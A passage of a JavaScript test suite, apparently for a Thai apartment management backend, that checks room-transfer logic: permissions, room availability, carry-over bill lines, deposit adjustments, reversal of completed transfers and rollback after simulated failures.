  check('2e-4(1): บิลเดือนที่ผู้เช่าใหม่เข้า → ค่าไฟของเดือนก่อนอยู่ที่แถวผู้เช่าเก่าเท่านั้น (ผู้เช่าใหม่มีแต่ค่าเช่า)', [dU.map(r => r.tenancyId), dU[0].lines.map(l => l.key).filter(k => k === 'elec' || k === 'rent'), dU[1].lines.map(l => l.key).filter(k => k === 'elec' || k === 'rent')], [[U2, U1], ['rent'], ['rent', 'elec']]);
  check('2e-4(4): ผู้เช่าที่ผูกการเข้าพักเดือนเดียวกันออกเรียงตามวันย้ายออก ไม่ error (comparator)', dU.length, 2);
  const sumU = as('billInv.get', { month: BM }).data;
  check('2e-fix8: สรุปบิลนับแถวผู้เช่าเดิมแยก (summary.ended) · ready ไม่รวมแถวที่ออกแล้ว',
    [sumU.summary.ready === sumU.rooms.filter(r => !r.ended && r.status === BILL_INV_READY).length, sumU.summary.ended.ready + sumU.summary.ended.incomplete + sumU.summary.ended.issued === sumU.rooms.filter(r => r.ended).length, sumU.rooms.filter(r => r.ended).length > 0], [true, true, true]);
  wipe();
}
onCloudflare_ = _cfHost;

console.log('\n── 2f-1. ย้ายห้อง (ขั้น 1-2 เซิร์ฟเวอร์): โครงสร้าง · สิทธิ์ · ห้องปลายทาง · กำหนดไว้ · ยืนยัน · เงินประกัน · ยกเลิก ──');
onCloudflare_ = () => true;
{
  const as = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const login = u => api('auth.login', { username: u, password: 'TestPass#2026' }).data.session;
  const edS = login('invedit'), vwS = login('rptview');
  const ed = (action, p) => api(action, Object.assign({ _session: edS }, p || {}));
  const vw = (action, p) => api(action, Object.assign({ _session: vwS }, p || {}));
  const props = PropertiesService.getScriptProperties();
  const TODAY = todayIso_(), addD = n => tenAddDays_(TODAY, n), TMK = TODAY.slice(0, 7).replace('-', '');
  const wipe = () => [SHEETS.MOVEIN_RECEIPTS, SHEETS.TENANCIES, SHEETS.TENANTS, SHEETS.BILL_INVOICES, SHEETS.BILL_PAYMENTS, SHEETS.FINANCE, SHEETS.BILL_METERS, SHEETS.BILL_ROOMS, SHEETS.ROOM_CONDITIONS,
    SHEETS.BOOKINGS, SHEETS.ROOM_TRANSFERS, SHEETS.BILL_CARRY_LINES, SHEETS.HORGA_RECEIPTS].forEach(clearSheet_);
  wipe();
  ['RO', 'RD', 'RC', 'RB'].forEach(pf => props.deleteProperty('BILL_' + pf + '_HW_' + TMK));
  horgaSeqReset_();

  // ---- โครงสร้าง ----
  check('ตารางใหม่ RoomTransfers/BillCarryLines อยู่ใน SHEETS + BILL_SHEETS (ไม่ซิงก์) · Tenancies มี movedFrom/movedTo ท้ายตาราง',
    [BILL_SHEETS.indexOf('RoomTransfers') >= 0, BILL_SHEETS.indexOf('BillCarryLines') >= 0, syncable_('RoomTransfers'), syncable_('BillCarryLines'),
      SCHEMA.Tenancies.slice(-2).map(c => c.key)], [true, true, false, false, ['movedFromTenancyId', 'movedToTenancyId']]);

  // ---- เส้นทาง/สิทธิ์ ----
  const acts = ['transfer.get', 'transfer.save', 'transfer.confirm', 'transfer.cancel', 'transfer.refund', 'transfer.carry.save'];
  check('คำสั่ง transfer.* ครบมีเส้นทาง · ทั้งหมด ADMIN เท่านั้น · คำสั่งเขียน = WRITE+MUTATING (get ไม่ใช่)',
    [acts.filter(a => typeof API_ROUTES[a] !== 'function').length, acts.every(a => ADMIN_ONLY_ACTIONS.test(a)), acts.map(a => WRITE_ACTIONS.test(a) && MUTATING_ACTIONS.test(a))],
    [0, true, [false, true, true, true, true, true]]);
  check('ผู้แก้ไข/ผู้ดูอย่างเดียวเรียก transfer.* ไม่ได้', acts.map(a => [ed(a, { tenancyId: 'x', id: 'x' }).ok, vw(a, { tenancyId: 'x', id: 'x' }).ok]).reduce((s, r) => s.concat(r), []).every(v => v === false), true);
  check('ใช้ไม่ได้นอก Cloudflare', (() => { onCloudflare_ = _cfHost; const r = [as('transfer.get', { tenancyId: 'x' }).ok, as('transfer.confirm', { tenancyId: 'x' }).ok]; onCloudflare_ = () => true; return r; })(), [false, false]);

  // ---- ตัวช่วย ----
  const mk = (room, name, extra) => { const r = as('tenancy.save', { record: Object.assign({ room: room, tenant: { name: name, phone: '0812345678' }, moveInDate: '2026-10-01', contractStart: '2026-10-01', contractMonths: 12 }, extra || {}) }); if (!r.ok) throw new Error(room + ' ' + r.error); return r.data.tenancy.id; };
  const mkRd = (tn, satang) => { const d = as('movein.draft.save', { record: { tenancyId: tn, kind: 'RD', lines: [{ key: 'deposit', label: 'เงินประกัน', satang: satang }] } }); return as('movein.confirm', { id: d.data.receipt.id, payDate: TODAY, channel: 'เงินสด', expectUpdatedAt: d.data.receipt.updatedAt }); };
  const tnRow = id => findRow_(SHEETS.TENANCIES, id);
  const roomRow = r => readRows_(SHEETS.ROOMS).filter(x => x.room === r)[0];
  const carryOf = tid => readRows_(SHEETS.BILL_CARRY_LINES).filter(c => c.transferId === tid);
  const issuedRc = () => readRows_(SHEETS.MOVEIN_RECEIPTS).filter(r => r.status === 'ออกแล้ว');
  const mt = (id, room, type, month, value, readAt) => insertRow_(SHEETS.BILL_METERS, { id: id, room: room, kind: 'ไฟ', month: month, type: type, value: value, readAt: readAt, status: 'มีผู้เช่า', photo: '', note: '', history: '', updatedBy: 'a', updatedAt: '2026-10-01T00:00:00.000Z' });
  const billRoom = room => insertRow_(SHEETS.BILL_ROOMS, { room: room, rentRoom: 3000, rentFurniture: 0, elecMethod: 'คิดตามจริง', elecRate: 8, elecParams: '{}', waterMethod: '', waterRate: '' });
  const rooms = (g, r) => g.data.rooms.filter(x => x.room === r)[0];

  // ---- ห้องปลายทาง ----
  const TA = mk('311', 'ผู้เช่า เอฟหนึ่ง'), TB = mk('314', 'ผู้เช่า เอฟสอง'), TC = mk('316', 'ผู้เช่า เอฟสาม'), TD = mk('211', 'ผู้เช่า เอฟสี่');
  mkRd(TA, 300000);
  as('tenancy.end', { id: TB, moveOutDate: addD(5), reason: 'ย้ายตามแผน' });
  const bkTenant = as('tenant.save', { record: { name: 'ผู้จอง เอฟ' } }).data.tenant.id;
  const bk = as('booking.save', { record: { room: '315', tenantId: bkTenant, channel: 'โทร', expectedMoveIn: addD(3), feeSatang: 0 } });
  check('เตรียมข้อมูล: จองห้อง 315 ได้', bk.ok, true);
  const sD = as('transfer.save', { tenancyId: TD, toRoom: '215', moveDate: addD(2) });
  check('กำหนดย้ายห้องล่วงหน้า 211 → 215: ok · สถานะ กำหนดไว้ · การเข้าพักยังอยู่ · ห้อง 211 ยังมีผู้เช่า',
    [sD.ok, sD.data.transfer.status, tnRow(TD).status, roomRow('211').status === 'ว่าง'], [true, 'กำหนดไว้', 'active', false]);
  readRows_(SHEETS.ROOMS).forEach(x => { if (x.status === 'มีผู้เช่า' && !readRows_(SHEETS.TENANCIES).some(t => t.room === x.room && t.status === 'active')) updateRow_(SHEETS.ROOMS, x._row, Object.assign({}, x, { status: 'ว่าง', tenant: '', phone: '', moveIn: '' })); });      // ผังห้องที่บอกมีผู้เช่าแต่ไม่มีทะเบียน ย้ายเข้าไม่ได้ → ล้างก่อนทดสอบ
  const g1 = as('transfer.get', { tenancyId: TA, moveDate: TODAY });
  check('transfer.get: ห้องเดิมไม่อยู่ในรายการ · 312 ว่าง เลือกได้ · 316 มีผู้เช่า · 315 มีการจอง · 215 กันไว้ย้ายห้อง',
    [g1.ok, !rooms(g1, '311'), rooms(g1, '312').label + '/' + rooms(g1, '312').selectable, rooms(g1, '316').label + '/' + rooms(g1, '316').selectable, rooms(g1, '315').label + '/' + rooms(g1, '315').selectable, rooms(g1, '215').label + '/' + rooms(g1, '215').selectable],
    [true, true, 'ว่าง/true', 'มีผู้เช่า/false', 'มีการจอง/false', 'กันไว้ย้ายห้อง/false']);
  check('ห้อง 314 ผู้เช่าย้ายออกใน 5 วัน: ย้ายวันนี้เลือกไม่ได้ · ย้ายหลังวันนั้นเลือกได้ · ป้าย "ว่างวันที่ dd/mm/yyyy"',
    [rooms(g1, '314').selectable, /^ว่างวันที่ \d\d\/\d\d\/\d{4}$/.test(rooms(g1, '314').label), rooms(as('transfer.get', { tenancyId: TA, moveDate: addD(6) }), '314').selectable], [false, true, true]);
  check('ห้องเดิมมีเงินประกัน: transfer.get เห็นเงินประกัน 300000', [g1.data.depositPlan.availSatang, g1.data.canTransfer], [300000, true]);
  check('ปลายทางที่เลือกไม่ได้ → ปฏิเสธทั้งตอนกำหนดไว้/ยืนยัน: มีผู้เช่า · จอง · กันไว้ · ห้องเดิม · ห้องที่ไม่มี',
    ['316', '315', '215', '311', '999'].map(r => [as('transfer.save', { tenancyId: TA, toRoom: r, moveDate: addD(3) }).ok, as('transfer.confirm', { tenancyId: TA, toRoom: r, moveDate: TODAY }).ok]).reduce((s, x) => s.concat(x), []).every(v => v === false), true);
  check('ย้ายห้องย้อนหลังด้วย save ไม่ได้', as('transfer.save', { tenancyId: TA, toRoom: '312', moveDate: addD(-1) }).ok, false);
  const sA = as('transfer.save', { tenancyId: TA, toRoom: '312', moveDate: addD(3), note: 'ทดสอบ' });
  check('กำหนด 311 → 312 ได้ · ซ้ำของการเข้าพักเดียวกันไม่ได้ · แก้ id เดิมได้ (เปลี่ยนวัน)',
    [sA.ok, as('transfer.save', { tenancyId: TA, toRoom: '312', moveDate: addD(4) }).ok, as('transfer.save', { id: sA.data.transfer.id, toRoom: '312', moveDate: addD(4) }).data.transfer.moveDate], [true, false, addD(4)]);
  check('ห้องที่กันไว้: จองห้อง/เข้าพักใหม่/กำหนดย้ายห้องของรายอื่นเข้าห้อง 312 ไม่ได้ (ทั้งสามทาง)',
    [as('booking.save', { record: { room: '312', tenantId: bkTenant, channel: 'โทร', expectedMoveIn: addD(9), feeSatang: 0 } }).ok,
      as('tenancy.save', { record: { room: '312', tenant: { name: 'คนใหม่ เอฟ' }, moveInDate: TODAY, contractStart: TODAY, contractMonths: 12 } }).ok,
      as('transfer.save', { tenancyId: TC, toRoom: '312', moveDate: addD(8) }).ok], [false, false, false]);
  check('การเข้าพักที่มีการย้ายห้องรออยู่: ตั้งวันย้ายออก/ออกใบ RO/ลบไม่ได้',
    [as('tenancy.end', { id: TA, moveOutDate: addD(20) }).ok, as('moveout.draft.save', { tenancyId: TA, mode: 'normal', moveOutDate: TODAY, lines: [] }).ok, as('tenancy.remove', { id: TA, reason: 'ทดสอบลบ' }).ok], [false, false, false]);
  check('ยืนยันก่อนถึงวันย้ายไม่ได้ (วันย้ายในอนาคต)', as('transfer.confirm', { id: sA.data.transfer.id }).ok, false);
  const cal = as('booking.calendar', { from: addD(-2), to: addD(20) }).data;
  const seg = (r, t) => cal.rooms.filter(x => x.room === r)[0].segments.filter(s => s.type === t)[0];
  check('ปฏิทิน: 312 มีช่วง transfer_in จากวันย้าย · 311 occupied สิ้นสุดวันย้าย + moving_out',
    [seg('312', 'transfer_in') && seg('312', 'transfer_in').from, seg('311', 'occupied').to, seg('311', 'moving_out') && seg('311', 'moving_out').to], [addD(4), addD(4), addD(4)]);
  check('transfer.get ของการเข้าพักที่มีการย้ายที่กำหนดไว้: แสดง scheduled · 312 เลือกได้ (ไม่นับว่าถูกกันโดยตัวเอง)', (() => { const g = as('transfer.get', { tenancyId: TA, moveDate: addD(4) }); return [g.data.scheduled.id === sA.data.transfer.id, rooms(g, '312').selectable]; })(), [true, true]);
  const cX = as('transfer.cancel', { id: sA.data.transfer.id });
  check('ยกเลิกการย้ายที่กำหนดไว้ ไม่ต้องใส่เหตุผล · ห้อง 312 กลับมาเลือกได้ · ยกเลิกซ้ำไม่ได้',
    [cX.ok, cX.data.transfer.status, cX.data.reversed, rooms(as('transfer.get', { tenancyId: TA }), '312').selectable, as('transfer.cancel', { id: sA.data.transfer.id }).ok], [true, 'ยกเลิก', false, true, false]);
  as('transfer.cancel', { id: sD.data.transfer.id });

  // ================= A: ย้ายทันที 311 → 312 (เงินประกันเพิ่ม เก็บ RD) =================
  billRoom('311'); billRoom('312');
  mt('MT-f1', '311', 'ตั้งต้น', '2026-10', 1000, '2026-10-01');
  const nameA = findRow_(SHEETS.TENANTS, tnRow(TA).tenantId).name;
  const base = { tenancyId: TA, toRoom: '312', moveDate: TODAY, meterElecAfter: 1050, lines: [{ key: 'clean_0', label: 'ค่าทำความสะอาด', satang: 50000 }, { key: 'asset_0', label: 'แอร์เสียหาย', satang: 300000 }],
    newMeterElec: 2000, assetOut: [{ label: 'แอร์', present: true, ok: false, note: 'พัง', photos: [] }], assetIn: [{ label: 'แอร์', present: true, ok: true, note: '', photos: [] }],
    deposit: { newSatang: 500000, diffMode: 'rd', rd: { channel: 'เงินสด' } } };
  const gp = as('transfer.get', base);
  check('ดูตัวอย่าง: ค่าไฟ 400 บาท + ทำความสะอาด + ทรัพย์สิน เป็นรายการยกยอด 3 บรรทัด · แผนเงินประกัน rd ส่วนต่าง 200000',
    [gp.data.calc.ok, gp.data.calc.carry.map(c => c.key + ':' + c.amountSatang), gp.data.depositPlan.mode, gp.data.depositPlan.diffSatang, gp.data.depositPlan.newTotalSatang],
    [true, ['move_elec:40000', 'move_clean:50000', 'move_damage:แอร์เสียหาย:300000'], 'rd', 200000, 500000]);
  check('เงินประกันห้องใหม่สูงกว่าเดิมแต่ไม่เลือกช่องทางรับเงิน → ปฏิเสธ ไม่เปลี่ยนอะไร',
    [as('transfer.confirm', Object.assign({}, base, { deposit: { newSatang: 500000, diffMode: 'rd', rd: {} } })).ok, tnRow(TA).status, readRows_(SHEETS.BILL_CARRY_LINES).length, readRows_(SHEETS.ROOM_TRANSFERS).filter(r => r.status === 'เสร็จ').length], [false, 'active', 0, 0]);
  const cfA = as('transfer.confirm', base);
  check('ยืนยันย้ายห้อง 311 → 312 สำเร็จ', [cfA.ok, cfA.error], [true, undefined]);
  const NA = cfA.ok ? cfA.data.tenancy.id : '', trA = cfA.ok ? cfA.data.transfer : { meta: {} };
  check('การเข้าพักเดิมจบ (เหตุผล ย้ายห้อง · วันย้าย=วันนี้ · ชี้การเข้าพักใหม่ · ไม่มี RO) · ห้อง 311 ว่าง',
    [tnRow(TA).status, tnRow(TA).endReason, tnRow(TA).moveOutDate, tnRow(TA).movedToTenancyId === NA, tnRow(TA).roId, roomRow('311').status, roomRow('311').tenant, readRows_(SHEETS.MOVEIN_RECEIPTS).filter(r => r.kind === 'RO').length], ['ended', 'ย้ายห้อง', TODAY, true, '', 'ว่าง', '', 0]);
  const nn = tnRow(NA);
  check('การเข้าพักใหม่: ห้อง 312 · ผู้เช่าคนเดิม · เข้าพักวันย้าย · ชี้ที่มา · สัญญาเดิมคัดลอก · ห้อง 312 มีผู้เช่า (เขียนกลับทะเบียนห้อง)',
    [nn.room, nn.tenantId === tnRow(TA).tenantId, nn.status, nn.moveInDate, nn.movedFromTenancyId === TA, nn.contractEnd === tnRow(TA).contractEnd, nn.contractMonths, roomRow('312').status, roomRow('312').tenant === nameA, roomRow('312').moveIn],
    ['312', true, 'active', TODAY, true, true, 12, 'มีผู้เช่า', true, TODAY]);
  check('รายการยกยอด 3 รายการ (ไฟ · ทำความสะอาด · ทรัพย์สิน) ผูกกับการเข้าพักใหม่ สถานะ รอ',
    [carryOf(trA.id).map(c => c.key + ':' + c.amountSatang + ':' + c.status + ':' + (c.tenancyId === NA)).join('|')], ['move_elec:40000:รอ:true|move_clean:50000:รอ:true|move_damage:แอร์เสียหาย:300000:รอ:true']);
  const mtr = readRows_(SHEETS.BILL_METERS);
  check('มิเตอร์: เลขย้ายออกห้อง 311 = 1050 (ชนิด ย้ายออก ผูกการเข้าพักเดิม) · เลขตั้งต้นห้อง 312 = 2000 เดือนที่ย้าย',
    [mtr.filter(m => m.room === '311' && m.type === 'ย้ายออก').map(m => m.value + '@' + m.note), mtr.filter(m => m.room === '312' && m.type === 'ตั้งต้น').map(m => m.value + '@' + m.month + '@' + m.readAt)], [['1050@' + TA], ['2000@' + TODAY.slice(0, 7) + '@' + TODAY]]);
  check('สภาพห้อง: ออกของการเข้าพักเดิม · เข้าของการเข้าพักใหม่',
    [!!roomCondFind_(TA, 'out'), !!roomCondFind_(NA, 'in'), !!roomCondFind_(NA, 'out'), trA.meta.cond.outCreated, trA.meta.cond.inCreated], [true, true, false, true, true]);
  const rdN = readRows_(SHEETS.MOVEIN_RECEIPTS).filter(r => r.kind === 'RD' && r.tenancyId === NA)[0];
  check('เงินประกัน: ออก RD ส่วนต่าง 200000 ให้การเข้าพักใหม่ (ออกแล้ว มีเลข) · เงินประกันรวมของห้องใหม่ 500000 · ไม่ลง Finance', [rdN && rdN.status, rdN && rdN.amountSatang, !!(rdN && rdN.docNo), moveOutDeposit_(nn, issuedRc()).satang, tnRow(NA).depositSatang, readRows_(SHEETS.FINANCE).length],
    ['ออกแล้ว', 200000, true, 500000, 500000, 0]);
  check('ไม่ต้องสรุปเงินประกันของห้องเดิม (depositPending=false) · การย้ายห้อง เสร็จ ชี้ทั้งสองการเข้าพัก · meta เก็บ RD',
    [tenancyDepositPending_(tnRow(TA), TODAY), trA.status, trA.fromTenancyId === TA, trA.toTenancyId === NA, trA.meta.deposit.rd.docNo === rdN.docNo, trA.meta.deposit.heldSatang], [false, 'เสร็จ', true, true, true, 300000]);
  check('ยืนยันซ้ำของการเข้าพักที่จบแล้วไม่ได้ · ใบย้ายออก/หักบิลของการเข้าพักเดิมไม่ได้',
    [as('transfer.confirm', base).ok, as('moveout.draft.save', { tenancyId: TA, mode: 'normal', moveOutDate: TODAY, lines: [] }).ok, as('moveout.deduct', { tenancyId: TA, invoiceId: 'x', satang: 1 }).ok], [false, false, false]);
  const gN = as('transfer.get', { tenancyId: NA });
  check('transfer.get ของการเข้าพักใหม่: เห็นประวัติการย้าย 1 รายการ + รายการยกยอด 3 รายการ · ย้ายต่อได้ (canTransfer) · เงินประกัน 500000', [gN.data.chain.length, gN.data.carry.length, gN.data.canTransfer, gN.data.depositPlan.availSatang], [1, 3, true, 500000]);
  check('moveout.get ของการเข้าพักใหม่: เงินประกันที่ตามมา + RD = 500000', as('moveout.get', { tenancyId: NA }).data.deposit.satang, 500000);

  // ---- รายการยกยอด: แก้/ลบ/เพิ่ม ----
  const cl = carryOf(trA.id);
  const cMan = as('transfer.carry.save', { tenancyId: NA, label: 'ส่วนต่างค่าเช่า', amountSatang: -20000 });
  check('เพิ่มรายการยกยอดเอง (manual) ติดลบได้ · แก้ยอดรายการค่าไฟเป็นติดลบไม่ได้ · แก้ชื่อ/ยอดบวกได้ · ลบ (ยกเลิก) ได้',
    [cMan.ok, cMan.data && cMan.data.carry.key, as('transfer.carry.save', { id: cl[0].id, amountSatang: -100 }).ok, as('transfer.carry.save', { id: cl[0].id, amountSatang: 45000, label: 'ค่าไฟ (แก้)' }).data.carry.amountSatang, as('transfer.carry.save', { id: cMan.data.carry.id, delete: true }).data.carry.status],
    [true, 'manual', false, 45000, 'ยกเลิก']);
  check('ผู้แก้ไข/ผู้ดูแก้รายการยกยอดไม่ได้ · เพิ่มให้การเข้าพักที่ไม่ได้ย้ายมาไม่ได้', [ed('transfer.carry.save', { id: cl[0].id, amountSatang: 1 }).ok, as('transfer.carry.save', { tenancyId: TB, label: 'x', amountSatang: 100 }).ok], [false, false]);
  as('transfer.carry.save', { id: cl[0].id, amountSatang: 40000, label: cl[0].label });

  // ================= B: ย้ายต่อ 312 → 112 (เงินประกันตามไป) =================
  billRoom('112');
  const cfB = as('transfer.confirm', { tenancyId: NA, toRoom: '112', moveDate: TODAY, noElec: true, lines: [] });
  const NB = cfB.ok ? cfB.data.tenancy.id : '';
  check('ย้ายต่อ 312 → 112: สำเร็จ · เงินประกันสะสม 500000 ตามไปห้องที่สาม · การเข้าพักที่สองจบ ย้ายห้อง · ห้อง 312 ว่าง · รายการยกยอดที่ค้างส่งต่อให้การเข้าพักที่สาม',
    [cfB.ok, NB && moveOutDeposit_(tnRow(NB), issuedRc()).satang, tnRow(NA).endReason, roomRow('312').status, roomRow('112').status, readRows_(SHEETS.BILL_CARRY_LINES).filter(c => c.tenancyId === NB && c.status === 'รอ').length], [true, 500000, 'ย้ายห้อง', 'ว่าง', 'มีผู้เช่า', 3]);
  check('การเข้าพักที่สามถือเงินประกันที่ตามมา (source transfer) 500000', NB ? [moveOutDeposit_(tnRow(NB), []).source, moveOutDeposit_(tnRow(NB), []).satang] : ['ไม่มีการเข้าพักที่สาม', 0], ['transfer', 500000]);

  // ================= C: เงินประกันลดลง — คืนเงิน · ลดในบิลถัดไป =================
  const TX = mk('411', 'ผู้เช่า เอฟห้า'), TY = mk('111', 'ผู้เช่า เอฟหก');
  mkRd(TX, 300000); mkRd(TY, 300000);
  const cfX = as('transfer.confirm', { tenancyId: TX, toRoom: '412', moveDate: TODAY, noElec: true, lines: [], deposit: { newSatang: 100000 } });
  const NX = cfX.ok ? cfX.data.tenancy.id : '';
  check('เงินประกันลดลง (ค่าเริ่มต้น = คืนเงิน): คืน 200000 · ห้องใหม่ถือ 100000 · ยังไม่ได้บันทึกว่าคืนแล้ว · ไม่มี RD · ไม่มีรายการยกยอดติดลบ',
    [cfX.ok, cfX.data.transfer.meta.deposit.mode, cfX.data.transfer.meta.deposit.refundSatang, cfX.data.transfer.meta.deposit.refund, NX && moveOutDeposit_(tnRow(NX), []).satang, readRows_(SHEETS.MOVEIN_RECEIPTS).filter(r => r.kind === 'RD' && r.tenancyId === NX).length, readRows_(SHEETS.BILL_CARRY_LINES).filter(c => c.tenancyId === NX).length],
    [true, 'refund', 200000, null, 100000, 0, 0]);
  const rf = as('transfer.refund', { id: cfX.data.transfer.id, date: TODAY, channel: 'โอน', note: 'ทดสอบ' });
  check('บันทึกคืนเงินประกัน: ok · เก็บวันที่/ช่องทาง · ไม่ลง Finance · วันอนาคต/ช่องทางผิดไม่ได้ · ล้างได้',
    [rf.ok, rf.data.transfer.meta.deposit.refund.channel, readRows_(SHEETS.FINANCE).length, as('transfer.refund', { id: cfX.data.transfer.id, date: addD(2), channel: 'โอน' }).ok, as('transfer.refund', { id: cfX.data.transfer.id, date: TODAY, channel: 'xx' }).ok, as('transfer.refund', { id: cfX.data.transfer.id, clear: true }).data.transfer.meta.deposit.refund],
    [true, 'โอน', 0, false, false, null]);
  const cfY = as('transfer.confirm', { tenancyId: TY, toRoom: '114', moveDate: TODAY, noElec: true, lines: [], newMeterElec: 500, deposit: { newSatang: 200000, diffMode: 'carry' } });
  const NY = cfY.ok ? cfY.data.tenancy.id : '';
  check('เงินประกันลดลง เลือกลดในบิลถัดไป: ไม่มีรายการยกยอดติดลบ · ห้องใหม่ถือเงินประกันเต็ม 300000 · ส่วนต่างรอหักบิล 100000 · ไม่มีการคืนเงิน',
    [cfY.ok, carryOf(cfY.data.transfer.id).length, NY && moveOutDeposit_(tnRow(NY), []).satang, cfY.data.transfer.meta.deposit.refundSatang, cfY.data.transfer.meta.deposit.offsetSatang, cfY.data.transfer.offsetPending], [true, 0, 300000, 0, 100000, 100000]);
  const mcY = as('transfer.carry.save', { tenancyId: NY, label: 'ทดสอบยกยอดเอง', amountSatang: 50000 });
  const mcNeg = as('transfer.carry.save', { tenancyId: NY, label: 'ส่วนลดเอง', amountSatang: -20000 });
  const cY = cfY.ok ? carryOf(cfY.data.transfer.id).concat(readRows_(SHEETS.BILL_CARRY_LINES).filter(c => c.tenancyId === NY && c.key === 'manual')) : [];
  check('รายการยกยอด manual เพิ่มเองได้ · ติดลบ (ส่วนลด) ได้', [mcY.ok, mcNeg.ok, mcNeg.ok && mcNeg.data.carry.amountSatang], [true, true, -20000]);
  as('transfer.carry.save', { id: mcNeg.data.carry.id, delete: true });
  check('เงินประกันห้องใหม่: ใส่ติดลบไม่ได้ · โหมดไม่ตรงกับส่วนต่างไม่ได้',
    [as('transfer.get', { tenancyId: NY, deposit: { newSatang: -1 } }).data.depositError ? 1 : 0, as('transfer.confirm', { tenancyId: NY, toRoom: '115', moveDate: TODAY, noElec: true, deposit: { newSatang: 400000, diffMode: 'refund' } }).ok], [1, false]);

  // ---- ยกเลิกการย้ายที่เสร็จแล้ว ----
  const tidY = cfY.data.transfer.id;
  insertRow_(SHEETS.BILL_INVOICES, { id: 'BI-2fY', month: TODAY.slice(0, 7), room: '114', tenant: 'x', tenancyId: NY, status: 'ออกแล้ว', docNo: 'INV' + TMK + '900001', issueDate: TODAY, dueDate: TODAY, lines: JSON.stringify([{ key: 'carry', carryId: cY[0].id, satang: 50000 }]), extras: '[]', subtotal: 50000, roundAdjust: 0, total: 50000, issuedBy: 'a', issuedAt: TODAY + 'T00:00:00Z' });
  check('รายการยกยอดที่ถูกบิลอ้าง: แก้ไม่ได้ · มีสถานะใช้แล้วใน transfer.get · ยกเลิกการย้ายไม่ได้ (ปฏิเสธ ไม่เปลี่ยนอะไร)',
    [as('transfer.carry.save', { id: cY[0].id, amountSatang: -5 }).ok, as('transfer.get', { tenancyId: NY }).data.carry.filter(c => c.used).length, as('transfer.cancel', { id: tidY, reason: 'ทดสอบยกเลิก' }).ok, tnRow(NY).status, tnRow(TY).status], [false, 1, false, 'active', 'ended']);
  check('ยกเลิกการย้ายที่เสร็จแล้วต้องมีเหตุผลอย่างน้อย 3 ตัวอักษร', as('transfer.cancel', { id: tidY, reason: 'ก' }).ok, false);
  deleteRow_(SHEETS.BILL_INVOICES, findRow_(SHEETS.BILL_INVOICES, 'BI-2fY')._row, findRow_(SHEETS.BILL_INVOICES, 'BI-2fY'));
  insertRow_(SHEETS.BILL_PAYMENTS, { id: 'BP-2fY', status: 'ยืนยันแล้ว', docNo: 'RC' + TMK + '900001', room: '114', payer: 'x', payerTenancyId: NY, payDate: TODAY, amount: 100, channel: 'เงินสด', allocations: '[]', creditAdded: 100, history: '[]', updatedAt: TODAY + 'T00:00:00Z' });
  check('มีใบเสร็จรับเงินของการเข้าพักใหม่ → ยกเลิกการย้ายไม่ได้', as('transfer.cancel', { id: tidY, reason: 'ทดสอบยกเลิก' }).ok, false);
  deleteRow_(SHEETS.BILL_PAYMENTS, findRow_(SHEETS.BILL_PAYMENTS, 'BP-2fY')._row, findRow_(SHEETS.BILL_PAYMENTS, 'BP-2fY'));
  const cnY = as('transfer.cancel', { id: tidY, reason: 'ย้ายผิดห้อง' });
  check('ยกเลิกการย้ายที่เสร็จแล้ว (ไม่มีบิล/ใบเสร็จ/RD): ย้อนทั้งชุด — การเข้าพักเดิมกลับมา active · การเข้าพักใหม่ถูกลบ · ห้องกลับสภาพเดิม',
    [cnY.ok, cnY.data && cnY.data.reversed, tnRow(TY).status, tnRow(TY).moveOutDate, tnRow(TY).endReason, tnRow(TY).movedToTenancyId, tnRow(NY).status + ':' + tnRow(NY).endReason + ':' + (tnRow(NY).movedFromTenancyId || '-'), roomRow('111').status, roomRow('114').status, roomRow('111').tenant === findRow_(SHEETS.TENANTS, tnRow(TY).tenantId).name],
    [true, true, 'active', '', '', '', 'ended:ยกเลิกการย้ายห้อง:-', 'มีผู้เช่า', 'ว่าง', true]);
  check('ย้อนการย้ายห้อง: การเข้าพักห้องใหม่ไม่ถูกลบแต่ไม่อยู่ในประวัติห้อง/ผู้เช่า/สายย้ายห้อง', [as('tenancy.listRoom', { room: '114' }).data.tenancies.length, as('tenant.get', { id: tnRow(TY).tenantId }).data.tenancies.some(t => t.id === NY), transferChainHasDescendant_(TY)], [0, false, false]);
  check('ย้อนแล้ว: รายการยกยอดถูกยกเลิก · เลขมิเตอร์ตั้งต้นห้องใหม่ถูกลบ · การย้ายสถานะ ยกเลิก · ย้ายใหม่ได้อีก',
    [carryOf(tidY).map(c => c.status).join(), readRows_(SHEETS.BILL_METERS).filter(m => m.room === '114').length, findRow_(SHEETS.ROOM_TRANSFERS, tidY).status, as('transfer.get', { tenancyId: TY }).data.canTransfer], ['ยกเลิก,ยกเลิก', 0, 'ยกเลิก', true]);

  // ================= D: พังกลางทาง → ย้อนทุกอย่าง =================
  const TZ = mk('115', 'ผู้เช่า เอฟเจ็ด');
  mkRd(TZ, 300000);
  mt('MT-f2', '115', 'ตั้งต้น', '2026-10', 1000, '2026-10-01'); billRoom('115');
  const snap = () => JSON.stringify([readRows_(SHEETS.TENANCIES).map(t => t.id + t.status + t.room).sort(), readRows_(SHEETS.BILL_METERS).map(m => m.id).sort(), readRows_(SHEETS.BILL_CARRY_LINES).length, readRows_(SHEETS.ROOM_TRANSFERS).length, readRows_(SHEETS.ROOM_CONDITIONS).length, issuedRc().length, roomRow('115').status, roomRow('216').status]);
  const before = snap();
  const _mm = moveInMeters_; moveInMeters_ = function () { throw new Error('จำลองมิเตอร์พัง'); };
  const bad = as('transfer.confirm', { tenancyId: TZ, toRoom: '216', moveDate: TODAY, meterElecAfter: 1010, lines: [{ key: 'clean_0', label: 'ทำความสะอาด', satang: 1000 }], newMeterElec: 5, assetOut: [{ label: 'แอร์', present: true, ok: true, note: '', photos: [] }], deposit: { newSatang: 400000, diffMode: 'rd', rd: { channel: 'เงินสด' } } });
  moveInMeters_ = _mm;
  check('พังกลางทาง (เลขมิเตอร์ห้องใหม่) → ปฏิเสธ · ไม่เหลืออะไรค้าง (การเข้าพัก/มิเตอร์/รายการยกยอด/การย้าย/สภาพห้อง/ใบ/ห้อง เหมือนก่อน)', [bad.ok, /จำลองมิเตอร์พัง/.test(bad.error || ''), snap() === before], [false, true, true]);
  const _sync = tenancySyncRoomRow_; let nth = 0;
  tenancySyncRoomRow_ = function (r) { nth++; if (nth === 1) throw new Error('จำลองห้องพัง'); return _sync(r); };
  const bad2 = as('transfer.confirm', { tenancyId: TZ, toRoom: '216', moveDate: TODAY, meterElecAfter: 1010, lines: [] });
  tenancySyncRoomRow_ = _sync;
